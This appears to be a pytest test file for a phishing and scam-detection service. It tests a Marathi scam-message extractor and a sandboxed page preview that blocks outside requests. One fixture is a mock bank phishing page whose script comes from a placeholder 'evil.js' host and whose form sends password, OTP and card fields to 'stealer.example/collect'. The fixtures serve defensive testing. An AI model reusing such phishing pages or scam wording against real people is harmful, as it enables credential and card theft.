from __future__ import annotations

import pytest
from fastapi.testclient import TestClient

from app.main import app
from app.services.extractor import extract_entities
from app.services.safe_preview import render_safe_preview_sync


@pytest.fixture()
def client() -> TestClient:
    return TestClient(app)


def test_marathi_scam_detection_in_message_extractor() -> None:
    msg = (
        "शेवटची सूचना: तुमचे महावितरण वीज कनेक्शन आज रात्री खंडित होईल. "
        "तातडीने बिल भरा व ओटीपी सांगा आणि पडताळणी करा."
    )
    ent = extract_entities(msg)
    assert len(ent.urgency_phrases) >= 2
    assert len(ent.credential_phrases) >= 2
    assert "महावितरण" in ent.impersonation_terms


def test_unmapped_url_returns_preview_unavailable_for_safety(client: TestClient) -> None:
    res = client.post(
        "/api/v1/gmail/alerts/safe-preview",
        json={"url": "https://unmapped-live-site.example/phish"},
    )
    assert res.status_code == 200
    data = res.json()
    assert data["available"] is False
    assert data["message"] == "Preview unavailable for safety"
    assert data["screenshot_data_url"] is None


def test_safe_preview_blocks_all_external_requests_and_extracts_findings() -> None:
    """Proves Playwright aborts any external resource / script request and extracts phishing findings."""
    malicious_local_html = """
    <!DOCTYPE html>
    <html>
    <head><title>ApexBharat Bank</title></head>
    <body>
      <h1>ApexBharat Bank Verification</h1>
      <img src="https://should-never-load.invalid/pixel.png" />
      <script src="https://should-never-load.invalid/evil.js"></script>
      <form action="https://stealer.example/collect" method="post">
        <label for="pw">Password</label>
        <input id="pw" type="password" name="password" />
        <label for="otp">OTP Code</label>
        <input id="otp" type="text" name="otp" />
        <label for="cc">Card Number</label>
        <input id="cc" type="text" name="card_number" />
      </form>
    </body>
    </html>
    """
    result = render_safe_preview_sync(
        "http://sbi-kyc-verify.example/login",
        override_html=malicious_local_html,
    )
    assert result["available"] is True
    assert result["label"] == "Simulated preview"
    assert result["external_requests_made"] == 0
    assert result["screenshot_data_url"].startswith("data:image/png;base64,")
    # Proof: any attempted subresource request was aborted by page.route("**/*", abort)
    assert result["blocked_requests_count"] >= 1

    findings = result["findings"]
    assert len(findings["password_fields"]) >= 1
    assert len(findings["otp_fields"]) >= 1
    assert len(findings["card_fields"]) >= 1
    assert "https://stealer.example/collect" in findings["form_actions"]
    assert any("ApexBharat Bank" in m for m in findings["brand_mismatches"])


def test_safe_preview_api_mapped_fixture(client: TestClient) -> None:
    res = client.post(
        "/api/v1/gmail/alerts/safe-preview",
        json={"url": "http://bit.ly/parcel-customs-demo.example"},
    )
    assert res.status_code == 200
    data = res.json()
    assert data["available"] is True
    assert data["simulated"] is True
    assert data["label"] == "Simulated preview"
    assert data["external_requests_made"] == 0
    assert data["screenshot_data_url"].startswith("data:image/png;base64,")
    assert "https://pay-grab.example/charge" in data["findings"]["form_actions"]
    assert len(data["findings"]["card_fields"]) >= 1
    assert len(data["findings"]["otp_fields"]) >= 1
